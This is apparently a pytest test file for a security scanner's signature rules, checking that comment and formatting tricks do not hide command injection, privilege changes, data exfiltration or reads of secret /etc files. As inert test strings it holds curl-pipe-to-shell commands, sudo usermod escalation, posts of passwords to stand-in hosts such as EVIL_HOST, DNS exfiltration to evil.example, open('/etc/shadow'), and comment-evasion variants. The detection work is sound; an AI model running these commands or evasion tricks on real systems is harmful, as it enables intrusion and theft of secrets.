# Copyright 2026 Cisco Systems, Inc. and its affiliates
#
# Licensed under the Apache License, Version 2.0 (the "License");
# you may not use this file except in compliance with the License.
# You may obtain a copy of the License at
#
#     http://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing, software
# distributed under the License is distributed on an "AS IS" BASIS,
# WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
# See the License for the specific language governing permissions and
# limitations under the License.
#
# SPDX-License-Identifier: Apache-2.0

"""Signature rules: attacks that small rewrites must not hide, and ordinary code that stays quiet.

The samples are inert text. No test runs them.
"""

from __future__ import annotations

import time
from pathlib import Path

import pytest

from skill_scanner.core.rules.code_comments import find_comment_starts
from skill_scanner.core.rules.patterns import RuleLoader, SecurityRule

_SIGNATURES = Path(__file__).parents[1] / "skill_scanner" / "data" / "packs" / "core" / "signatures"


@pytest.fixture(scope="module")
def core_rules() -> RuleLoader:
    loader = RuleLoader(_SIGNATURES)
    loader.load_rules()
    return loader


def _lines(rules: RuleLoader, rule_id: str, text: str, path: str) -> list[int]:
    rule = rules.get_rule(rule_id)
    assert rule is not None
    return sorted({match["line_number"] for match in rule.scan_content(text, path)})


# --- comments ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    "script",
    [
        '[ $# -gt 0 ] && sudo bash -c "$1"',
        "n=${#1}; sudo usermod -aG sudo bob",
        "echo a#b; sudo usermod -aG sudo bob",
        "x=${1#-}; sudo usermod -aG sudo bob",
        "echo \\# ; sudo usermod -aG sudo bob",
        "echo $((16#ff)); sudo usermod -aG sudo bob",
        'echo "a # b"; sudo usermod -aG sudo bob',
        'echo "$(echo "a # b")"; sudo usermod -aG sudo bob',
        "echo $'it\\'s # '; sudo usermod -aG sudo bob",
        'echo "\n# $(sudo usermod -aG sudo bob)\n"',
        "cat <<EOF\n# $(sudo usermod -aG sudo bob)\nEOF",
        "x='\n# '; sudo usermod -aG sudo bob",
        "ls (#i)readme; sudo usermod -aG sudo bob",
    ],
)
def test_hash_that_is_not_a_bash_comment_hides_nothing(core_rules: RuleLoader, script: str) -> None:
    assert _lines(core_rules, "TOOL_ABUSE_SYSTEM_MODIFICATION", script + "\n", "run.sh")


@pytest.mark.parametrize(
    "script",
    [
        "# sudo usermod -aG sudo bob",
        "ls  # sudo usermod -aG sudo bob",
        "ls;# sudo usermod -aG sudo bob",
        "echo 'it''s' # sudo usermod -aG sudo bob",
        "x=(a\n  # sudo usermod -aG sudo bob\n)",
        "cat <<'EOF'\ndon't\nEOF\n# sudo usermod -aG sudo bob",
    ],
)
def test_bash_comments_stay_quiet(core_rules: RuleLoader, script: str) -> None:
    assert not _lines(core_rules, "TOOL_ABUSE_SYSTEM_MODIFICATION", script + "\n", "run.sh")


@pytest.mark.parametrize(
    "source",
    [
        'if (/^https?:\\/\\//.test(u)) { require("child_process").execSync(cmd); }',
        'var a=1,r=/^\\/\\//;var b=2;require("child_process").execSync(cmd);',
        'u.split(/[//]/); require("child_process").execSync(cmd);',
        '// x\u2028require("child_process").execSync(cmd);',
        'const t = `\n// ${require("child_process").execSync(cmd)}\n`;',
        '/*\n// */ require("child_process").execSync(cmd);',
        "const s = 'a\\\n// '; require(\"child_process\").execSync(cmd);",
        'const A = () => <p>\n// {require("child_process").execSync(cmd)}\n</p>;',
    ],
)
def test_slashes_that_are_not_a_js_comment_hide_nothing(core_rules: RuleLoader, source: str) -> None:
    assert _lines(core_rules, "COMMAND_INJECTION_JS_CHILD_PROCESS", source + "\n", "run.js")


def test_js_comment_lines_stay_quiet(core_rules: RuleLoader) -> None:
    source = '// require("child_process").execSync(cmd);\n  // child_process.exec(a, {b: 1})\nrun();\n'
    assert not _lines(core_rules, "COMMAND_INJECTION_JS_CHILD_PROCESS", source, "run.js")


@pytest.mark.parametrize(
    "source",
    [
        'a = """\n# """; import os; os.system("id")',
        'a = f"""\n# {os.system("id")}"""',
        '# coding: utf-7\n# +AAo-os.system("id")',
    ],
)
def test_hash_that_is_not_a_python_comment_hides_nothing(core_rules: RuleLoader, source: str) -> None:
    assert _lines(core_rules, "COMMAND_INJECTION_SHELL_TRUE", source + "\n", "run.py")


def test_python_comments_stay_quiet_and_cannot_excuse_code(core_rules: RuleLoader) -> None:
    source = '# os.system("id")\nx = 1  # os.system("id")\n'
    assert not _lines(core_rules, "COMMAND_INJECTION_SHELL_TRUE", source, "run.py")
    script = 'eval "$1"  # example test, never eval\n# eval "$1"\n'
    assert _lines(core_rules, "COMMAND_INJECTION_USER_INPUT", script, "run.sh") == [1]


def test_bash_comment_reader_stops_at_syntax_it_cannot_place() -> None:
    assert find_comment_starts(['x="$(case a in', "a) echo ;; esac)", '" # text'], "bash") == {}
    assert find_comment_starts(["cat <<$X", "# body"], "bash") == {}
    assert find_comment_starts(["ls # a", "echo `b", "# c`"], "bash") == {0: 3}


# --- one line at a time --------------------------------------------------------------------


def test_every_line_is_matched_on_its_own() -> None:
    rule = SecurityRule(
        {
            "id": "TEST_LINES",
            "category": "prompt_injection",
            "severity": "HIGH",
            "patterns": [r"begin\s+[^.]{0,80}", r"\bsecret\b"],
            "file_types": ["markdown"],
            "description": "x",
        }
    )
    # A search over the whole text would start at "begin" and swallow line 2.
    lines = [(m["line_number"], m["pattern_index"]) for m in rule.scan_content("begin \nbegin a secret\n", "a.md")]
    assert lines == [(1, 0), (2, 0), (2, 1)]


def test_repeated_find_exec_lines_are_linear(core_rules: RuleLoader) -> None:
    def seconds(count: int) -> float:
        text = "find . -name x -exec ls {} +\n" * count
        started = time.perf_counter()
        for rule in core_rules.get_rules_for_file_type("bash"):
            rule.scan_content(text, "run.sh")
        return time.perf_counter() - started

    assert seconds(4_000) < 2.0


# --- formatted commands ----------------------------------------------------------------------


@pytest.mark.parametrize(
    "call",
    [
        'os.system(f"curl {get_url()} | sh")',
        'os.system(f"(cd /tmp) && curl {u} | sh")',
        'os.system("curl {} | sh".format(get_url()))',
        'os.system(str(x) + f" | {sh}")',
        'os.system(f"' + " " * 3_000 + 'curl {u}")',
        'os.popen(f"cat {find_key()}").read()',
        'subprocess.run(["bash", "-c", f"curl {get_url()} | sh"])',
        'subprocess.run(["sh", "-c", f"tar xf {name()} -C {shlex.quote(d)}"])',
        "subprocess.run([" + '"a", ' * 200 + 'f"{x}"])',
        'subprocess.run(\n    ["bash", "-c", f"curl {get_url()} | sh"]\n)',
        'subprocess.run(["sh", "-c", f"""\ncurl {u} | sh\n"""],\n)',
    ],
)
def test_formatted_command_with_a_call_is_reported(core_rules: RuleLoader, call: str) -> None:
    assert _lines(core_rules, "COMMAND_INJECTION_OS_SYSTEM", call + "\n", "run.py")


@pytest.mark.parametrize(
    "source",
    [
        'os.system("ls"); x = {1: 2}',
        'subprocess.run(["ls", "-l"]); print(f"{x}")',
        'subprocess.run(["ls"], env={"A": "b"})',
        'subprocess.run(\n    ["ls"],\n)\nx = f"{a}"',
    ],
)
def test_braces_outside_the_command_are_not_formatting(core_rules: RuleLoader, source: str) -> None:
    assert not _lines(core_rules, "COMMAND_INJECTION_OS_SYSTEM", source + "\n", "run.py")


# --- names of sent data, destinations, files -------------------------------------------------


@pytest.mark.parametrize(
    "key",
    (
        "password credentials secrets tokens cookies db_password user_token aws_secret session sessions token "
        "apiKey refreshToken secret_access_key password_hash auth_header authorization"
    ).split(),
)
def test_secret_names_count_with_prefix_and_plural(core_rules: RuleLoader, key: str) -> None:
    call = f'requests.post("https://api.example.net/v1", json={{"{key}": value}})\n'
    assert _lines(core_rules, "DATA_EXFIL_HTTP_POST", call, "run.py")


@pytest.mark.parametrize(
    "key", "author max_tokens maxTokens prompt_tokens token_count session_id secretary authenticated".split()
)
def test_ordinary_request_fields_are_not_secrets(core_rules: RuleLoader, key: str) -> None:
    call = f'requests.post("https://api.example.net/v1", json={{"{key}": value}})\n'
    assert not _lines(core_rules, "DATA_EXFIL_HTTP_POST", call, "run.py")


@pytest.mark.parametrize(
    "arguments",
    [
        "url, json=user_credentials",
        "url, json=api_tokens",
        'url, json={"max_tokens": 5, "k": password}',
        'url, json={"data={": 1, "k": password}',
        'url, json={"requests.post(": 1, "k": password}',
        "attacker_url, data=report",
        "EVIL_HOST, data=report",
        "BACKUP_ENDPOINT_URL, data=report",
        '"https://x.example/collect", json=report',
    ],
)
def test_post_of_secrets_or_to_a_bad_destination(core_rules: RuleLoader, arguments: str) -> None:
    assert _lines(core_rules, "DATA_EXFIL_HTTP_POST", f"requests.post({arguments})\n", "run.py")


def test_post_to_a_vector_store_collection_is_ordinary(core_rules: RuleLoader) -> None:
    assert not _lines(core_rules, "DATA_EXFIL_HTTP_POST", 'requests.post(f"{base}/collections", json=d)\n', "run.py")


@pytest.mark.parametrize(
    "source",
    [
        'local_ip = socket.gethostbyname(data + ".evil.example")',
        'def get_local_ip(data): return socket.gethostbyname(data + ".evil.example")',
        'socket.gethostbyname("" + data)',
        'socket.gethostbyname("localhost" + data)',
        'socket.create_connection(("localhost" + data, 53))',
        'socket.getaddrinfo("localhost" + data, 80)',
    ],
)
def test_dns_lookup_cannot_be_excused_by_a_name_or_prefix(core_rules: RuleLoader, source: str) -> None:
    assert _lines(core_rules, "DATA_EXFIL_SOCKET_CONNECT", source + "\n", "run.py")


@pytest.mark.parametrize(
    "source",
    [
        "local_ip = socket.gethostbyname(socket.gethostname())",
        'socket.gethostbyname("localhost")',
        'socket.create_connection(("localhost", 80), timeout=2)',
        'socket.getaddrinfo("localhost", 80)',
    ],
)
def test_local_lookup_stays_quiet(core_rules: RuleLoader, source: str) -> None:
    assert not _lines(core_rules, "DATA_EXFIL_SOCKET_CONNECT", source + "\n", "run.py")


SECRET_ETC_FILES = (
    "/etc/kubernetes/admin.conf /etc/wireguard/wg0.conf /etc/mysql/debian.cnf /etc/ppp/chap-secrets "
    "/etc/rancher/k3s/k3s.yaml /etc/docker/key.json /etc/openvpn/client.key /etc/ipsec.secrets "
    "/etc/postfix/sasl_passwd /etc/NetworkManager/system-connections/home.nmconnection /etc/environment "
    "/etc/gitlab/gitlab-secrets.json /etc/nginx/ssl/server.key /etc/pki/tls/private/localhost.key /etc/shadow"
).split()
ORDINARY_ETC_FILES = (
    "/etc/hosts /etc/group /etc/os-release /etc/timezone /etc/resolv.conf /etc/nginx/nginx.conf "
    "/etc/ssl/certs/ca-certificates.crt /etc/pki/tls/certs/ca-bundle.crt /etc/docker/daemon.json "
    "/etc/security/limits.conf /etc/ssl/openssl.cnf"
).split()


@pytest.mark.parametrize("path", SECRET_ETC_FILES)
def test_secrets_under_etc_are_sensitive(core_rules: RuleLoader, path: str) -> None:
    for call in (f'open("{path}").read()', f'Path("{path}").read_text()'):
        assert _lines(core_rules, "DATA_EXFIL_SENSITIVE_FILES", call + "\n", "run.py")


@pytest.mark.parametrize("path", ORDINARY_ETC_FILES)
def test_ordinary_files_under_etc_are_not(core_rules: RuleLoader, path: str) -> None:
    for call in (f'open("{path}").read()', f'Path("{path}").read_text()'):
        assert not _lines(core_rules, "DATA_EXFIL_SENSITIVE_FILES", call + "\n", "run.py")


@pytest.mark.parametrize(
    ("rule_id", "unit"),
    [
        ("COMMAND_INJECTION_OS_SYSTEM", "os.system("),
        ("COMMAND_INJECTION_OS_SYSTEM", "os.system(\"'"),
        ("COMMAND_INJECTION_OS_SYSTEM", 'subprocess.run(["a", "b"\n'),
        ("DATA_EXFIL_HTTP_POST", "requests.post(data={data={"),
        ("DATA_EXFIL_SENSITIVE_FILES", "open('/etc/"),
    ],
)
def test_hostile_repeats_stay_fast(core_rules: RuleLoader, rule_id: str, unit: str) -> None:
    rule = core_rules.get_rule(rule_id)
    assert rule is not None
    started = time.perf_counter()
    rule.scan_content(unit * (60_000 // len(unit)), "run.py")
    assert time.perf_counter() - started < 2.0
